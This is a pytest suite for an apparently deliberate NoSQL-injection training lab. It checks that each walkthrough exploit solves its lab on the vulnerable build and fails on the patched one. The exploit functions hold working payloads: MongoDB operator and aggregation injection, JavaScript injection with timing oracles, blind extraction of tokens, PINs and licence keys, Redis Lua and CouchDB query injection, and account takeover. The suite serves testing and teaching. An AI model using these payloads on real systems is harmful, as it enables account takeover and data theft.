"""Every lab, four checks (PLAN.md §10):

  test_benign[LAB]                the feature works normally in both builds
  test_exploit[LAB-vulnerable]    the walkthrough's exploit solves the lab (validator: solved, by the expected rule)
  test_exploit[LAB-secure]        the same exploit against the patched build fails, the lab stays unsolved and no
                                  target record appears in the secure build's observations
  test_reset[LAB]                 reset gives a new generation, new secrets, an unsolved lab, and keeps progress

The exploits are the payloads the walkthroughs teach; blind labs extract their secret end to end.
"""
from __future__ import annotations

import hashlib
import json
import re
import string
import time

import pytest

from conftest import ADMIN_EMAIL, AFFILIATE, JORDAN, SELLER, SHOP, V, Shop, csrf_of

from nexamart2_validator.labs import LAB_IDS

NEW_ADMIN_PW = "Takeover-Pass-2026!"
CODE_ALPHABET = sorted("ABCDEFGHJKLMNPQRSTUVWXYZ23456789")


def bisect(oracle_in, alphabet):
    """Find the member of `alphabet` for which oracle_in(subset) is true, halving each time."""
    cands = list(alphabet)
    while len(cands) > 1:
        half = cands[: len(cands) // 2]
        cands = half if oracle_in(half) else cands[len(cands) // 2:]
    return cands[0] if cands and oracle_in(cands) else None


def regex_class(chars):
    return "[" + "".join(re.escape(c) for c in chars) + "]"


def add_to_cart(c, sku="HOM-001"):
    r = c.form("/cart/add", {"sku": sku, "qty": "1"}, page="/cart")
    assert r.status_code == 200


def checkout(c, **extra):
    return c.form("/checkout", extra, page="/checkout")


# ====================================================================================================== exploits
def x_opr01(c, f, mode):
    r = c.page("/orders/track", params={"order": f["target_order"], "email[$ne]": "x"})
    if mode == "vulnerable":
        assert r.status_code == 200 and f"Order {f['target_order']}" in r.text
    else:
        assert r.status_code == 404


def x_opr02(c, f, mode):
    c.login(*JORDAN)
    add_to_cart(c)
    seen = []
    for _ in range(12):
        # code[$ne]=x first; then exclude every code the shop has already applied with code[$nin][]=...
        data = [("code[$nin][]", s) for s in seen] or [("code[$ne]", "x")]
        token = csrf_of(c.page("/cart").text)
        r = c.post(SHOP + "/cart/coupon", data=data + [("_csrf", token)], timeout=30)
        m = re.search(r"([A-Z0-9-]{4,32}) applied: ", r.text)
        if not m:
            break
        code = m.group(1)
        if code.startswith("NM2STAFF-"):
            break
        seen.append(code)
        c.form("/cart/coupon/remove", {}, page="/cart")
    r = checkout(c)
    if mode == "vulnerable":
        assert "NM2STAFF-" in r.text or "You saved" in r.text
    else:
        assert "NM2STAFF-" not in r.text


def x_opr03(c, f, mode):
    c.staff_login("sam.ortiz", "Support-Desk-2026")
    r = c.page("/admin/customers", params={"filter[region][$ne]": "EU", "filter[name.last]": "Ellison-Vance"})
    if mode == "vulnerable":
        assert "Ellison-Vance" in r.text and "KEY" in r.text
    else:
        assert "Ellison-Vance" not in r.text and "Check the filters" in r.text


def x_auth01(c, f, mode):
    c.form("/account/login/code/request", {"email": ADMIN_EMAIL}, page="/account/login")
    r = c.form("/account/login/code", {"email": ADMIN_EMAIL, "code[$ne]": "000000"}, page="/account/login?mode=code")
    if mode == "vulnerable":
        assert r.url.endswith("/admin") and "Dashboard" in r.text
    else:
        assert r.status_code == 401


def x_auth02(c, f, mode):
    seen, team = [], None
    for _ in range(16):
        body = {"username": {"$nin": seen} if seen else {"$regex": "^"}, "passwordDigest": {"$ne": ""}}
        r = c.api("/api/staff/session", body)
        if r.status_code != 200:
            break
        d = r.json()
        team = d["team"]
        if team == "Finance":
            break
        seen.append(d["username"])
    if mode == "vulnerable":
        assert team == "Finance"
    else:
        assert r.status_code == 401


def x_auth03(c, f, mode):
    c.form("/account/recover", {"email": ADMIN_EMAIL}, page="/account/recover")
    r = c.api("/api/account/recovery/complete", {"email": ADMIN_EMAIL, "token": {"$ne": None}, "newPassword": NEW_ADMIN_PW})
    if mode == "vulnerable":
        assert r.status_code == 200, r.text
        c.login(ADMIN_EMAIL, NEW_ADMIN_PW)
    else:
        assert r.status_code == 400
        r = c.form("/account/login", {"email": ADMIN_EMAIL, "password": NEW_ADMIN_PW}, page="/account/login")
        assert r.status_code == 401


def x_bool01(c, f, mode):
    def oracle(pattern):
        r = c.form("/giftcards/balance", {"code[$regex]": pattern}, page="/giftcards")
        return "This card has a balance" in r.text

    if mode == "secure":
        assert not oracle("^NM2C-")
        return
    assert oracle("^NM2C-") and not oracle("^NM2Z-")
    code = "NM2C-"
    for pos in range(12):
        ch = bisect(lambda sub: oracle("^" + re.escape(code) + regex_class(sub)), CODE_ALPHABET)
        assert ch, f"no character at position {pos}"
        code += ch + ("-" if pos in (3, 7) else "")
    c.login(*JORDAN)
    add_to_cart(c)
    r = checkout(c, giftCard=code)
    assert "Gift card" in r.text and "Thank you" in r.text


def x_bool02(c, f, mode):
    def oracle(cond):
        email = f"x' || (this.username == 'mara.quinn' && {cond}) || 'a' == 'b"
        d = c.page("/api/account/email-available", params={"email": email}).json()
        return d.get("available") is False and "error" not in d

    if mode == "secure":
        a = c.page("/api/account/email-available", params={"email": "x' || (this.pos.pin.charAt(0) == '0') || 'a' == 'b"}).json()
        b = c.page("/api/account/email-available", params={"email": "x' || (this.pos.pin.charAt(0) != '0') || 'a' == 'b"}).json()
        assert a == b and "error" in a
        return
    assert oracle("true") and not oracle("false")
    pin = ""
    for i in range(6):
        digit = bisect(lambda sub: oracle(f"'{''.join(sub)}'.indexOf(this.pos.pin.charAt({i})) >= 0"), list("0123456789"))
        pin += digit
    r = c.form("/store/pos", {"username": "mara.quinn", "pin": pin}, page="/store/pos")
    assert "till open" in r.text


def x_blind01(c, f, mode):
    c.form("/account/recover", {"email": ADMIN_EMAIL}, page="/account/recover")

    def oracle(pattern):
        return c.api("/api/account/recovery/verify", {"token": {"$regex": pattern}}).status_code == 204

    if mode == "secure":
        assert not oracle("^")
        return
    assert oracle("^") and not oracle("^#")
    alphabet = sorted(string.ascii_lowercase + string.digits)
    token = ""
    for _ in range(20):
        token += bisect(lambda sub: oracle("^" + token + regex_class(sub)), alphabet)
    assert oracle("^" + token + "$")
    r = c.api("/api/account/recovery/complete", {"email": ADMIN_EMAIL, "token": token, "newPassword": NEW_ADMIN_PW})
    assert r.status_code == 200, r.text
    c.login(ADMIN_EMAIL, NEW_ADMIN_PW)


def x_blind02(c, f, mode):
    c.login(*JORDAN)
    order = f["licence_order"]

    def timed(cond, sleep_ms=700):
        q = f"x') >= 0 || (this.orderNumber == '{order}' && {cond} && sleep({sleep_ms})) || ('a"
        t = time.time()
        r = c.page("/account/orders", params={"q": q})
        assert r.status_code == 200
        return time.time() - t

    base = min(timed("false") for _ in range(3))
    if mode == "secure":
        assert timed("true", 1500) < base + 0.45
        return
    assert timed("true") > base + 0.45
    key = ""
    positions = [4, 5, 6, 7, 9, 10, 11, 12, 14, 15, 16, 17]
    for pos in positions:
        def is_in(sub, pos=pos):
            return timed(f"'{''.join(sub)}'.indexOf(this.fulfilment.licenseKeys[0].charAt({pos})) >= 0") > base + 0.45
        key += bisect(is_in, CODE_ALPHABET)
    licence = f"NXS-{key[0:4]}-{key[4:8]}-{key[8:12]}"
    r = c.form("/account/licenses/activate", {"key": licence}, page="/account/licenses")
    assert "Licence activated" in r.text


def x_api01(c, f, mode):
    r = c.api("/api/products/search", {"q": "", "filters": {"status": "upcoming"}})
    if mode == "vulnerable":
        items = r.json()["items"]
        assert items and all(i["status"] == "upcoming" for i in items)
    else:
        assert r.status_code == 400


def x_api02(c, f, mode):
    c.login(*JORDAN)
    r = c.api("/api/orders", {"filter": {"customerId": {"$ne": None}, "billing.name": "Dalia Ferreira"}})
    if mode == "vulnerable":
        orders = r.json()["orders"]
        assert orders and all(o["name"] == "Dalia Ferreira" for o in orders)
    else:
        assert r.status_code == 400


def x_agg01(c, f, mode):
    c.login(*AFFILIATE)
    r = c.api("/api/partners/commissions/report", {"filter": {"affiliateId": {"$exists": True}, "status": "approved"}, "groupBy": "period"})
    if mode == "vulnerable":
        assert r.status_code == 200 and r.json()["total"] > 1000
    else:
        assert r.status_code == 400
    c.form("/partners/payouts", {}, page="/partners/commissions")


def x_agg02(c, f, mode):
    c.staff_login("lee.nakamura", "Flagship-Store-2026")
    r = c.page("/admin/reports/sales", params={"groupBy": "$ROOT", "from": "2026-06-01", "to": "2026-12-01"})
    if mode == "vulnerable":
        assert "unitCostCents" in r.text and "Aurora X2 Espresso Machine" in r.text
    else:
        assert "unitCostCents" not in r.text and "could not be produced" in r.text


def x_agg03(c, f, mode):
    c.staff_login("noor.haddad", "Insights-2026")
    stage = {"$unionWith": {"coll": "users", "pipeline": [{"$match": {"roles": "administrator"}},
                                                          {"$project": {"username": 1, "email": 1, "apiKeys": 1}}]}}
    r = c.api("/api/analytics/query", {"dataset": "orders", "metric": "revenue", "period": "90d", "stages": [stage]})
    if mode == "vulnerable":
        rows = r.json()["rows"]
        assert any(row.get("username") == "administrator" for row in rows)
    else:
        assert r.status_code == 400


def x_sec01(c, f, mode):
    c.login(*JORDAN)
    c.form("/account/saved-searches", {"name": "Lamps", "q": "x') >= 0 || this.status == 'upcoming' || ('a",
                                       "categoryId": "home", "alert": "on"}, page="/account/saved-searches")
    r = c.form("/account/alerts/run", {}, page="/account/alerts")
    if mode == "vulnerable":
        assert "Coming soon" in r.text
    else:
        assert "Coming soon" not in r.text


def x_sec02(c, f, mode):
    c.login(*JORDAN)
    c.form("/account/profile/preferences", {"favouriteCategory": "kitchen",
                                            "favouriteBrand": '", "audience": "trade", "brand": {"$ne": ""}, "status": "published'},
           page="/account/profile")
    r = c.page("/dashboard")
    trade = ("Espresso Cups, trade pack of 48", "Commercial Burr Grinder K10")
    if mode == "vulnerable":
        assert any(t in r.text for t in trade)
    else:
        assert not any(t in r.text for t in trade)


def x_mdb01(c, f, mode):
    c.login(*SELLER)
    r = c.api("/api/customers/search", {"email": {"$ne": ""}, "accountNumber": {"$ne": ""}})
    assert r.status_code in (200, 400) and not r.json().get("verified")
    raw = json.dumps({"email": "margaret.ellison-vance@example.org",
                      "accountNumber": {"$regularExpression": {"pattern": ".*", "options": ""}}})
    r = c.post(SHOP + "/api/customers/search", data=raw, headers={"Content-Type": "application/json"}, timeout=30)
    if mode == "vulnerable":
        d = r.json()
        assert d["verified"] and d["buyer"]["name"] == "Margaret Ellison-Vance"
    else:
        assert r.status_code == 400


def x_red01(c, f, mode):
    r = c.page("/search/suggest", params={"q": "la", "category": "home} | @status:{upcoming"})
    s = r.json()["suggestions"]
    if mode == "vulnerable":
        assert any(x["status"] == "upcoming" for x in s)
    else:
        assert not any(x.get("status") == "upcoming" for x in s)


def x_red02(c, f, mode):
    c.login(*JORDAN)
    ref = f["learner_ref"]
    probe = "1 do return {1, table.concat(redis.call('SCAN', '0', 'MATCH', 'nm2:red02:*', 'COUNT', '1000')[2], ' ')} end"
    r = c.form("/drops/aurora-x2-launch/reserve", {"sku": "AX2-LTD", "qty": probe}, page="/drops/aurora-x2-launch")
    key = f"nm2:red02:drop:aurora-x2-launch:reservations:AX2-LTD"
    if mode == "vulnerable":
        assert key in r.text
        payload = f"1 redis.call('HSET', '{key}', '{ref}', '1') do return {{1, 0}} end"
        r = c.form("/drops/aurora-x2-launch/reserve", {"sku": "AX2-LTD", "qty": payload}, page="/drops/aurora-x2-launch")
        assert "Reserved!" in r.text
    else:
        assert "You can reserve one or two" in r.text
        r = c.form("/drops/aurora-x2-launch/reserve", {"sku": "AX2-LTD", "qty": "1"}, page="/drops/aurora-x2-launch")
        assert "sold out" in r.text


def x_cdb01(c, f, mode):
    c.login(*SELLER)
    r = c.api("/seller/api/payouts/search", {"selector": {"seller_id": {"$gt": None}},
                                              "fields": ["_id", "seller_id", "seller_name", "amount", "bank_last4"]})
    if mode == "vulnerable":
        sellers = {p["seller_id"] for p in r.json()["payouts"]}
        assert len(sellers) > 1
        r = c.api("/seller/api/payouts/search", {"selector": {"seller_id": "S-1187"}})
        assert all(p["_id"].startswith("S-1187:") for p in r.json()["payouts"]) and r.json()["payouts"]
    else:
        assert r.status_code == 400


def x_cdb02(c, f, mode):
    c.login(*SELLER)
    r = c.page("/seller/statements", params={"from": '2026-01"]&startkey=["', "to": '2026-06"]&endkey=[{},"'})
    if mode == "vulnerable":
        assert "Northwind Pottery" in r.text and "Copperleaf Home" in r.text
    else:
        assert "Northwind Pottery" not in r.text and "valid period" in r.text


# ---------------------------------------------------------------------------------------------- API labs: REST
REPAIR_HEADERS = {"X-Requested-With": "XMLHttpRequest"}
MARGARET_EMAIL = "margaret.ellison-vance@example.org"
JORDAN_CASE = "RC-300106"
JORDAN_COMPANY = "Blake & Moss Studio"


def b64url(obj) -> str:
    import base64
    return base64.urlsafe_b64encode(json.dumps(obj).encode()).decode().rstrip("=")


def un_b64url(text: str):
    import base64
    return json.loads(base64.urlsafe_b64decode(text + "=" * (-len(text) % 4)))


def x_rest01(c, f, mode):
    r = c.api("/api/v2/pickups/lookup", {"store": "S-01", "code": {"$gt": 0}})
    if mode == "vulnerable":
        assert r.status_code == 200, r.text
        assert r.json()["pickup"]["customer"] != "Jordan Blake" and r.json()["pickup"]["store"] == "S-01"
    else:
        assert r.status_code == 400


def x_rest02(c, f, mode):
    assert c.page("/api/v2/products", params={"category": "kitchen"}).status_code == 200
    r = c.page("/api/v1/products", params={"filter": json.dumps({"audience": "trade"})})
    if mode == "vulnerable":
        assert r.status_code == 200, r.text
        products = r.json()["products"]
        assert products and all(p["audience"] == "trade" for p in products)
    else:
        assert r.status_code == 410


def x_rest03(c, f, mode):
    probe = c.api("/api/v2/repairs/lookup", {"caseNumber": {"$ne": "x"}, "email": MARGARET_EMAIL})
    assert probe.status_code == 400  # the JSON body is checked in both builds
    r = c.post(SHOP + "/api/v2/repairs/lookup", data={"caseNumber[$ne]": "x", "email": MARGARET_EMAIL},
               headers=REPAIR_HEADERS, timeout=30)
    if mode == "vulnerable":
        assert r.status_code == 200, r.text
        assert r.json()["repair"]["customer"] == "Margaret Ellison-Vance"
    else:
        assert r.status_code == 400


def x_rest04(c, f, mode):
    assert c.page("/api/v2/products/HOM-001", params={"fields": "name,supplier"}).status_code == 400
    r = c.page("/api/v2/products/HOM-001", params={"fields[name]": "1", "fields[cost]": "$supplier.unitCostCents"})
    if mode == "vulnerable":
        assert r.status_code == 200, r.text
        product = r.json()["product"]
        assert isinstance(product["cost"], int) and product["name"]
    else:
        assert r.status_code == 400


def x_rest05(c, f, mode):
    c.login(*JORDAN)
    plain = c.request("PATCH", SHOP + "/api/v2/me/billing-profile", json={"company": "x"}, timeout=30)
    assert plain.status_code == 405
    r = c.post(SHOP + "/api/v2/me/billing-profile", json={"company": {"$ne": JORDAN_COMPANY}},
               headers={"X-HTTP-Method-Override": "PATCH"}, timeout=30)
    invoices = c.page("/api/v2/me/invoices")
    if mode == "vulnerable":
        assert r.status_code == 200, r.text
        companies = {i["company"] for i in invoices.json()["invoices"]}
        assert companies and JORDAN_COMPANY not in companies
    else:
        assert r.status_code == 400
        assert {i["company"] for i in invoices.json()["invoices"]} == {JORDAN_COMPANY}


def x_rest06(c, f, mode):
    assert c.page("/api/v2/waitlists/UPC-LAP").status_code == 403
    r = c.page("/api/v2/waitlists/UPC-LA*")
    if mode == "vulnerable":
        assert r.status_code == 200, r.text
        assert any(e.get("email") for e in r.json()["entries"])
    else:
        assert r.status_code == 400


def x_rest07(c, f, mode):
    c.login(*JORDAN)

    def batch(codes):
        reqs = [{"id": str(i), "method": "POST", "path": "/coupons/validate", "body": {"code": {"$regex": "^" + re.escape(x)}}}
                for i, x in enumerate(codes)]
        r = c.api("/api/v2/batch", {"requests": reqs})
        assert r.status_code == 200, r.text
        return r.json()["responses"]

    if mode == "secure":
        out = batch(["NM2STAFF-"])
        assert out[0]["status"] == 400
        return
    assert batch(["NM2STAFF-"])[0]["body"]["valid"] is True
    code = "NM2STAFF-"
    for _ in range(6):
        out = batch([code + ch for ch in CODE_ALPHABET])
        hits = [CODE_ALPHABET[int(x["id"])] for x in out if x["body"].get("valid")]
        assert len(hits) == 1, out
        code += hits[0]
    r = c.api("/api/v2/coupons/validate", {"code": code})
    assert r.status_code == 200 and r.json()["valid"] is True


def x_rest08(c, f, mode):
    c.login(*SELLER)
    first = c.page("/api/v2/seller/payouts").json()
    assert first["next"] and all(p["_id"].startswith("S-1043:") for p in first["payouts"])
    if mode == "vulnerable":
        state = un_b64url(first["next"])
        assert state["selector"]["seller_id"] == "S-1043"
        state["selector"]["seller_id"] = "S-1187"
        state.pop("bookmark", None)
        r = c.page("/api/v2/seller/payouts", params={"cursor": b64url(state)})
        assert r.status_code == 200, r.text
        assert r.json()["payouts"] and all(p["_id"].startswith("S-1187:") for p in r.json()["payouts"])
    else:
        forged = {"selector": {"type": "payout", "seller_id": "S-1187"}}
        assert c.page("/api/v2/seller/payouts", params={"cursor": b64url(forged)}).status_code == 400


def x_rest09(c, f, mode):
    c.login(*JORDAN)
    spec = c.page("/api/v2/openapi.internal.json").json()
    assert "/internal/licences/verify" in spec["paths"]
    assert "/internal/licences/verify" not in c.page("/api/v2/openapi.json").json()["paths"]
    order = f["licence_order"]

    def oracle(pattern):
        return c.api("/api/v2/internal/licences/verify", {"orderNumber": order, "key": {"$regex": pattern}}).status_code == 204

    if mode == "secure":
        r = c.api("/api/v2/internal/licences/verify", {"orderNumber": order, "key": {"$regex": "^NXS-"}})
        assert r.status_code == 400
        return
    assert oracle("^NXS-") and not oracle("^NXZ-")
    key = "NXS-"
    for pos in range(12):
        key += bisect(lambda sub: oracle("^" + re.escape(key) + regex_class(sub)), CODE_ALPHABET)
        if pos in (3, 7):
            key += "-"
    r = c.api("/api/v2/internal/licences/verify", {"orderNumber": order, "key": key})
    assert r.status_code == 204


EXPLOITS = {
    "OPR-01": x_opr01, "OPR-02": x_opr02, "OPR-03": x_opr03, "AUTH-01": x_auth01, "AUTH-02": x_auth02,
    "AUTH-03": x_auth03, "BOOL-01": x_bool01, "BOOL-02": x_bool02, "BLIND-01": x_blind01, "BLIND-02": x_blind02,
    "API-01": x_api01, "API-02": x_api02, "AGG-01": x_agg01, "AGG-02": x_agg02, "AGG-03": x_agg03,
    "SEC-01": x_sec01, "SEC-02": x_sec02, "MDB-01": x_mdb01, "RED-01": x_red01, "RED-02": x_red02,
    "CDB-01": x_cdb01, "CDB-02": x_cdb02,
    "REST-01": x_rest01, "REST-02": x_rest02, "REST-03": x_rest03, "REST-04": x_rest04, "REST-05": x_rest05,
    "REST-06": x_rest06, "REST-07": x_rest07, "REST-08": x_rest08, "REST-09": x_rest09,
}


# ====================================================================================================== benign use
def search_filters(c, category):
    """What each build's own search page sends (see public/js/search.js)."""
    return {"categoryId": category} if c.mode == "vulnerable" else {"category": category}


def b_customer_basics(c, f):
    c.login(*JORDAN)
    assert c.page("/account/orders").status_code == 200


BENIGN = {
    "OPR-01": lambda c, f: (c.login(*JORDAN), c.page("/account/orders")) and None,
    "OPR-02": lambda c, f: (c.login(*JORDAN), add_to_cart(c), c.form("/cart/coupon", {"code": "WELCOME10"}, page="/cart")),
    "OPR-03": lambda c, f: (c.staff_login("sam.ortiz", "Support-Desk-2026"), c.page("/admin/customers", params={"filter[tier]": "gold"})),
    "AUTH-01": lambda c, f: c.form("/account/login/code/request", {"email": JORDAN[0]}, page="/account/login"),
    "AUTH-02": lambda c, f: c.staff_login("sam.ortiz", "Support-Desk-2026"),
    "AUTH-03": lambda c, f: c.form("/account/recover", {"email": JORDAN[0]}, page="/account/recover"),
    "BOOL-01": lambda c, f: c.form("/giftcards/balance", {"code": "NM2G-AAAA-BBBB-CCCC"}, page="/giftcards"),
    "BOOL-02": lambda c, f: c.page("/api/account/email-available", params={"email": JORDAN[0]}),
    "BLIND-01": lambda c, f: c.api("/api/account/recovery/verify", {"token": "abcdefghijklmnopqrst"}),
    "BLIND-02": lambda c, f: (c.login(*JORDAN), c.page("/account/orders", params={"q": "lamp"})),
    "API-01": lambda c, f: c.api("/api/products/search", {"q": "lamp", "filters": search_filters(c, "home")}),
    "API-02": lambda c, f: (c.login(*JORDAN), c.api("/api/orders", {"filter": {}})),
    "AGG-01": lambda c, f: (c.login(*AFFILIATE), c.page("/partners/commissions")),
    "AGG-02": lambda c, f: (c.staff_login("lee.nakamura", "Flagship-Store-2026"), c.page("/admin/reports/sales", params={"groupBy": "brand"})),
    "AGG-03": lambda c, f: (c.staff_login("noor.haddad", "Insights-2026"), c.page("/admin/analytics")),
    "SEC-01": lambda c, f: (c.login(*JORDAN), c.page("/account/saved-searches")),
    "SEC-02": lambda c, f: (c.login(*JORDAN), c.page("/account/profile")),
    "MDB-01": lambda c, f: (c.login(*SELLER), c.page("/seller/verify-buyer")),
    "RED-01": lambda c, f: c.page("/search/suggest", params={"q": "lamp"}),
    "RED-02": lambda c, f: c.page("/drops/aurora-x2-launch"),
    "CDB-01": lambda c, f: (c.login(*SELLER), c.api("/seller/api/payouts/search", {"selector": {"status": "paid"}})),
    "CDB-02": lambda c, f: (c.login(*SELLER), c.page("/seller/statements", params={"from": "2026-01", "to": "2026-06"})),
}

def b_rest01(c, f):
    c.login(*JORDAN)
    mine = c.page("/api/v2/me/pickups").json()["pickups"]
    assert mine and mine[0]["store"] == "S-03"
    r = c.api("/api/v2/pickups/lookup", {"store": "S-03", "code": mine[0]["code"]})
    assert r.status_code == 200 and r.json()["pickup"]["customer"] == "Jordan Blake", r.text
    assert c.api("/api/v2/pickups/lookup", {"store": "S-03", "code": 100000}).status_code == 404


def b_rest05(c, f):
    c.login(*JORDAN)
    r = c.api("/api/v2/me/billing-profile", {"company": JORDAN_COMPANY, "vatId": "GB284119307"}, method="PUT")
    assert r.status_code == 200, r.text
    r = c.post(SHOP + "/api/v2/me/billing-profile", json={"vatId": "GB284119308"}, headers={"X-HTTP-Method-Override": "PATCH"}, timeout=30)
    assert r.status_code == 200 and r.json()["profile"]["vatId"] == "GB284119308", r.text


def b_rest08(c, f):
    c.login(*SELLER)
    first = c.page("/api/v2/seller/payouts").json()
    second = c.page("/api/v2/seller/payouts", params={"cursor": first["next"]}).json()
    ids = [p["_id"] for p in first["payouts"] + second["payouts"]]
    assert len(ids) == 20 == len(set(ids)) and all(i.startswith("S-1043:") for i in ids)


BENIGN.update({
    "REST-01": b_rest01,
    "REST-02": lambda c, f: c.page("/api/v2/products", params={"category": "kitchen"}),
    "REST-03": lambda c, f: c.api("/api/v2/repairs/lookup", {"caseNumber": JORDAN_CASE, "email": JORDAN[0]}),
    "REST-04": lambda c, f: c.page("/api/v2/products/HOM-001", params={"fields": "name,price,rating"}),
    "REST-05": b_rest05,
    "REST-06": lambda c, f: c.page("/api/v2/waitlists"),
    "REST-07": lambda c, f: (c.login(*JORDAN), c.api("/api/v2/coupons/validate", {"code": "WELCOME10"})),
    "REST-08": b_rest08,
    "REST-09": lambda c, f: (c.login(*JORDAN), c.api("/api/v2/internal/licences/verify", {"orderNumber": f["licence_order"], "key": "NXS-AAAA-BBBB-CCCC"})),
})

BENIGN_CHECK = {
    "OPR-02": lambda c: "Discount (WELCOME10)" in c.page("/cart").text,
    "OPR-03": lambda c: "Customers" in c.page("/admin/customers").text,
    "BOOL-02": lambda c: c.page("/api/account/email-available", params={"email": JORDAN[0]}).json()["available"] is False,
    "API-01": lambda c: c.api("/api/products/search", {"q": "lamp", "filters": search_filters(c, "home")}).json()["count"] >= 1,
    "API-02": lambda c: len(c.api("/api/orders", {"filter": {}}).json()["orders"]) >= 1,
    "RED-01": lambda c: len(c.page("/search/suggest", params={"q": "lamp"}).json()["suggestions"]) >= 1,
    "CDB-01": lambda c: all(p["_id"].startswith("S-1043:") for p in c.api("/seller/api/payouts/search", {"selector": {"status": "paid"}}).json()["payouts"]),
    "CDB-02": lambda c: "Copperleaf Home" in c.page("/seller/statements", params={"from": "2026-01", "to": "2026-06"}).text,
    "REST-02": lambda c: len(c.page("/api/v2/products", params={"category": "kitchen"}).json()["items"]) >= 1,
    "REST-03": lambda c: c.api("/api/v2/repairs/lookup", {"caseNumber": JORDAN_CASE, "email": JORDAN[0]}).json()["repair"]["customer"] == "Jordan Blake",
    "REST-04": lambda c: set(c.page("/api/v2/products/HOM-001", params={"fields": "name,price"}).json()["product"]) >= {"name", "price"},
    "REST-05": lambda c: {i["company"] for i in c.page("/api/v2/me/invoices").json()["invoices"]} == {JORDAN_COMPANY},
    "REST-06": lambda c: len(c.page("/api/v2/waitlists/UPC-SKY").json()["entries"]) == 10,
    "REST-07": lambda c: c.api("/api/v2/coupons/validate", {"code": "WELCOME10"}).json()["valid"] is True,
    "REST-09": lambda c: c.api("/api/v2/internal/licences/verify", {"orderNumber": "NM2-120117", "key": "NXS-AAAA-BBBB-CCCC"}).status_code == 404,
}


# ====================================================================================================== the tests
@pytest.mark.parametrize("lab", LAB_IDS)
def test_benign(lab):
    st = V.wait_ready(lab)
    for mode in ("vulnerable", "secure"):
        c = Shop(lab, mode)
        BENIGN[lab](c, st["facts"])
        if lab in BENIGN_CHECK:
            assert BENIGN_CHECK[lab](c), f"{lab} benign check failed in the {mode} build"
    assert not V.state(lab)["solved"]


@pytest.mark.parametrize("lab,mode", [(l, m) for l in LAB_IDS for m in ("vulnerable", "secure")],
                         ids=[f"{l}-{m}" for l in LAB_IDS for m in ("vulnerable", "secure")])
def test_exploit(lab, mode):
    V.reset(lab)
    st = V.wait_ready(lab)
    c = Shop(lab, mode)
    EXPLOITS[lab](c, st["facts"], mode)
    after = V.state(lab)
    if mode == "vulnerable":
        assert after["solved"], f"{lab} was not marked solved; evidence: {after['evidence']}"
        assert after["evidence"] and after["evidence"][-1]["text"]
    else:
        assert not after["solved"], f"{lab} was solved through the patched build: {after['evidence']}"
        leaked = [o for o in V.observations(lab) if o.get("build") == "secure" and o.get("targetsHit")]
        assert not leaked, f"target records left the patched build: {leaked[:2]}"


@pytest.mark.parametrize("lab", LAB_IDS)
def test_reset(lab):
    before = V.wait_ready(lab)
    V.post(f"/v1/labs/{lab}/progress", {"event": "hint", "index": 1})
    out = V.reset(lab)
    after = V.wait_ready(lab)
    assert out["generation"] == before["generation"] + 1 == after["generation"]
    assert not after["solved"]
    assert after["facts"]["seller_api_key"] != before["facts"]["seller_api_key"]
    assert after["progress"].get("hintsRevealed", 0) >= 1
